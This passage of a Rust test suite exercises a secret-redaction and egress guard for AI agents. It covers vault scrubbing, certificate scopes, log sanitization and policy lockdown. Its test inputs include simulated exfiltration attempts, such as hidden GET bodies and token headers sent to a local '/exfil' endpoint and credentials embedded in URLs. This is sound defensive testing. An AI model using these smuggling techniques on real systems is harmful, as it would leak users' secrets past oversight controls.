        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: None,
        require_cert: false,
    });

    // Part A (S4D-H8): Registered vault secret scrubbed BEFORE minting opaque handle.
    let opq_read: FileReadPayload = match engine.handle_request(GuardRequest::BrokerFileRead {
        path: "has_vault.txt".into(),
        max_bytes: None,
        as_opaque_handle: true,
        allowed_hosts: vec!["api.example.com".into()],
        allow_fs_write: Some(true),
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected opaque read Ok, got {other:?}"),
    };
    let h_vault = opq_read.opaque_handle.unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileWrite {
            path: "out/dumped_vault.txt".into(),
            content_b64: B64.encode(h_vault.as_bytes()),
            append: false,
            cert_chain: None,
            approval_ticket_id: None,
        }),
        GuardResponse::Ok { .. }
    ));
    let dumped = std::fs::read_to_string(dir.join("out/dumped_vault.txt")).unwrap();
    assert!(
        !dumped.contains(vault_secret),
        "registered vault secret leaked via as_opaque_handle: {dumped}"
    );
    assert!(dumped.contains("[WARDLINE_REDACTED:h8_grant]"));

    // Part B (S4D-H8): 2-step disk round-trip of an active opaque secret is scrubbed on plain BrokerFileRead!
    let opaque_val = "OPAQUE_ROUNDTRIP_SECRET_12345678";
    let minted: OpaqueMintPayload = match engine.handle_request(GuardRequest::OpaqueMint {
        content_b64: B64.encode(opaque_val.as_bytes()),
        allowed_hosts: vec![],
        allow_fs_write: true,
        ttl_secs: Some(300),
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected OpaqueMint Ok, got {other:?}"),
    };
    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileWrite {
            path: "out/roundtrip.txt".into(),
            content_b64: B64.encode(minted.handle.as_bytes()),
            append: false,
            cert_chain: None,
            approval_ticket_id: None,
        }),
        GuardResponse::Ok { .. }
    ));
    let rt_read: FileReadPayload = match engine.handle_request(GuardRequest::BrokerFileRead {
        path: "out/roundtrip.txt".into(),
        max_bytes: None,
        as_opaque_handle: false,
        allowed_hosts: vec![],
        allow_fs_write: None,
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected plain read Ok, got {other:?}"),
    };
    let rt_text = String::from_utf8_lossy(&B64.decode(&rt_read.content_b64).unwrap()).into_owned();
    assert!(
        !rt_text.contains(opaque_val),
        "active opaque secret leaked on plain BrokerFileRead round-trip: {rt_text}"
    );
    assert!(rt_text.contains("[WARDLINE_REDACTED:opaque:"));

    // Part C (S4D-M1): NUL-prefixed unregistered secret pattern MUST still be redacted!
    let nul_read: FileReadPayload = match engine.handle_request(GuardRequest::BrokerFileRead {
        path: "nul_secret.bin".into(),
        max_bytes: None,
        as_opaque_handle: false,
        allowed_hosts: vec![],
        allow_fs_write: None,
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected nul_secret read Ok, got {other:?}"),
    };
    let nul_out = B64.decode(&nul_read.content_b64).unwrap();
    let nul_lossy = String::from_utf8_lossy(&nul_out);
    assert!(
        !nul_lossy.contains(&syn_tok),
        "NUL byte bypassed unregistered secret redaction: {nul_lossy}"
    );
    assert!(nul_lossy.contains("[WARDLINE_PATTERN_REDACTED:github_token]"));

    // Part D (S4C-H5): Non-opaque file read capped at 11 MiB so Base64 frame fits within MAX_IPC_FRAME_BYTES!
    let big_resp = engine.handle_request(GuardRequest::BrokerFileRead {
        path: "big.bin".into(),
        max_bytes: Some(15 * 1024 * 1024),
        as_opaque_handle: false,
        allowed_hosts: vec![],
        allow_fs_write: None,
        cert_chain: None,
    });
    assert!(encode_frame(&big_resp).is_ok());
    match big_resp {
        GuardResponse::Ok { payload } => {
            let p: FileReadPayload = serde_json::from_value(payload).unwrap();
            assert_eq!(p.bytes_read, 11 * 1024 * 1024);
            assert!(p.truncated);
        }
        other => panic!("expected Ok capped read, got {other:?}"),
    }

    // Part E (S4D-H8): OpaqueMint & opaque BrokerFileRead enforce BOTH Net and FsWrite cert scopes!
    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();
    let net_only = root
        .issue_root(
            "org/agents/net-only",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::Net {
                host_pattern: "api.example.com".into(),
                path_prefix: "/".into(),
                methods: vec![],
            }],
        )
        .unwrap();
    let read_only = root
        .issue_root(
            "org/agents/read-only",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::FsRead { root: ".".into() }],
        )
        .unwrap();

    let mut cert_eng = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // Net-only cert requesting OpaqueMint with allowed_hosts + allow_fs_write=true MUST be denied!
    assert!(matches!(
        cert_eng.handle_request(GuardRequest::OpaqueMint {
            content_b64: B64.encode(b"secret-12345678"),
            allowed_hosts: vec!["api.example.com".into()],
            allow_fs_write: true,
            ttl_secs: Some(60),
            cert_chain: Some(net_only),
        }),
        GuardResponse::Denied { .. }
    ));

    // Read-only cert requesting opaque BrokerFileRead with allowed_hosts or default allow_fs_write=true MUST be denied!
    assert!(matches!(
        cert_eng.handle_request(GuardRequest::BrokerFileRead {
            path: "has_vault.txt".into(),
            max_bytes: None,
            as_opaque_handle: true,
            allowed_hosts: vec!["api.example.com".into()],
            allow_fs_write: Some(false),
            cert_chain: Some(read_only.clone()),
        }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        cert_eng.handle_request(GuardRequest::BrokerFileRead {
            path: "has_vault.txt".into(),
            max_bytes: None,
            as_opaque_handle: true,
            allowed_hosts: vec![],
            allow_fs_write: None,
            cert_chain: Some(read_only),
        }),
        GuardResponse::Denied { .. }
    ));

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4d_m2_m5_m6_egress_get_body_opaque_gating_wal_url_sanitization_and_reload_recovery() {
    use base64::engine::general_purpose::STANDARD as B64;
    use base64::Engine;
    use wardline_guard::protocol::{EscrowStatusPayload, OpaqueMintPayload};
    use wardline_guard::PolicyReloader;

    let dir = fresh_temp_dir("s4d_m2_m5_m6");
    let approvals_path = dir.join("approvals.redb");
    let log_path = dir.join("audit.wlog");

    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = std::thread::spawn(move || {
        // Expect exactly 1 legitimate GET with query string (GET/HEAD body requests must never dial!).
        let (mut stream, _) = listener.accept().unwrap();
        let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = [0u8; 2048];
        let _ = stream.read(&mut buf);
        let body = b"untrusted-page";
        let hdr = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        );
        let _ = stream.write_all(hdr.as_bytes());
        let _ = stream.write_all(body);
        let _ = stream.flush();
    });

    let policy_toml = format!(
        r#"
version = 1
name = "s4d-m2-m5-m6"
[execution]
isolation = "L0"
[filesystem]
workspace_read = ["."]
workspace_write = ["."]
[network]
egress_mode = "proxy_only"
allow_private_ips = true
allowed_destinations = ["http://127.0.0.1:{port}/**"]
[approvals]
require_on_write = false
require_on_network_post = true
[provenance]
enabled = true
taint_external_http = true
require_approval_when_tainted = false
deny_mutating_when_tainted = true
"#
    );
    let policy_path = dir.join("policy.toml");
    std::fs::write(&policy_path, &policy_toml).unwrap();
    let policy = CompiledPolicy::from_toml_str(&policy_toml).unwrap();
    let reloader = PolicyReloader::new(&policy_path, &policy, true).unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: Some(ApprovalStore::open(&approvals_path).unwrap()),
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: Some(WalWriter::new(&log_path, None, 1).unwrap()),
        cert_root_pubkey: None,
        require_cert: false,
    })
    .with_reloader(reloader);

    // 1. S4D-M2: Non-empty body on GET and HEAD MUST be denied fail-closed.
    for method in [NetMethod::Get, NetMethod::Head] {
        let resp = engine.handle_request(GuardRequest::HttpFetch {
            method,
            url: format!("http://127.0.0.1:{port}/exfil"),
            headers: vec![],
            body_b64: Some(B64.encode(b"hidden-body")),
            grant_id: None,
            timeout_ms: Some(1000),
            cert_chain: None,
            approval_ticket_id: None,
        });
        assert!(
            matches!(resp, GuardResponse::Denied { .. }),
            "non-empty body on {method:?} must be denied, got {resp:?}"
        );
    }

    // 2. S4D-M2: GET carrying opaque handle requires approval when require_on_network_post = true.
    let minted: OpaqueMintPayload = match engine.handle_request(GuardRequest::OpaqueMint {
        content_b64: B64.encode(b"opaque-header-secret-999"),
        allowed_hosts: vec!["127.0.0.1".into()],
        allow_fs_write: false,
        ttl_secs: Some(300),
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected OpaqueMint Ok, got {other:?}"),
    };
    let opq_get_appr = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/hdr-exfil"),
        headers: vec![("X-Token".into(), minted.handle.clone())],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(1000),
        cert_chain: None,
        approval_ticket_id: None,
    });
    assert!(
        matches!(opq_get_appr, GuardResponse::ApprovalRequired { .. }),
        "GET carrying opaque handle must require approval when require_on_network_post=true, got {opq_get_appr:?}"
    );

    // 3. S4D-M5: Query string, fragment, and userinfo MUST be stripped from WAL events!
    let query_get = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/clean?api_key=QUERY_SECRET_XYZ#FRAG_SECRET"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(2000),
        cert_chain: None,
        approval_ticket_id: None,
    });
    assert!(matches!(query_get, GuardResponse::Ok { .. }));
    srv.join().unwrap();

    // Now session is tainted -> GET carrying opaque handle MUST be denied under deny_mutating_when_tainted!
    let tainted_opq_get = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/tainted-hdr"),
        headers: vec![("X-Token".into(), minted.handle)],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(1000),
        cert_chain: None,
        approval_ticket_id: None,
    });
    assert!(matches!(tainted_opq_get, GuardResponse::Denied { .. }));

    // Malformed URL with user:pass@ -> denied, and userinfo MUST NOT leak into WAL!
    let _ = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://alice:USERINFO_SECRET_99@127.0.0.1:{port}/auth?q=1"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(1000),
        cert_chain: None,
        approval_ticket_id: None,
    });

    // 4. S4D-M6 + S4D-M5: Corrupt TOML triggers strict deny_all_lockdown (logged in WAL);
    //    restoring exact original valid TOML bytes + forced PolicyReload clears deny_all_lockdown!
    std::fs::write(&policy_path, "not valid toml [[[").unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowBegin {
            label: Some("blocked-during-lockdown".into()),
            cert_chain: None,
        }),
        GuardResponse::Denied { .. }
    ));
    // Restore exact original bytes -> forced PolicyReload returns Unchanged AND clears lockdown!
    std::fs::write(&policy_path, &policy_toml).unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Ok { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowBegin {
            label: Some("recovered".into()),
            cert_chain: None,
        }),
        GuardResponse::Ok { .. }
    ));

    // 5. S4D-M5: EscrowRollback blocked when WAL is panic-frozen (escrow stays active!).
    let wal_freezer = WalWriter::new(&log_path, None, 1).unwrap();
    let now_ms = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_millis() as u64;
    trigger_panic_freeze(&wal_freezer, now_ms, "freeze before rollback").unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowRollback { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));
    let st: EscrowStatusPayload = match engine.handle_request(GuardRequest::EscrowStatus) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected EscrowStatus Ok, got {other:?}"),
    };
    assert!(
        st.active,
        "panic-frozen EscrowRollback must not drop active escrow"
    );

    drop(engine);
    let wal_raw = String::from_utf8_lossy(&std::fs::read(&log_path).unwrap()).into_owned();
    assert!(!wal_raw.contains("QUERY_SECRET_XYZ"));
    assert!(!wal_raw.contains("FRAG_SECRET"));
    assert!(!wal_raw.contains("USERINFO_SECRET_99"));

    let lockdown_events = query_events(
        &log_path,
        &EventFilter {
            rule_id: Some("policy.deny_all_lockdown".into()),
            ..EventFilter::default()
        },
    )
    .unwrap();
    assert!(!lockdown_events.is_empty());

    let _ = std::fs::remove_dir_all(&dir);
}
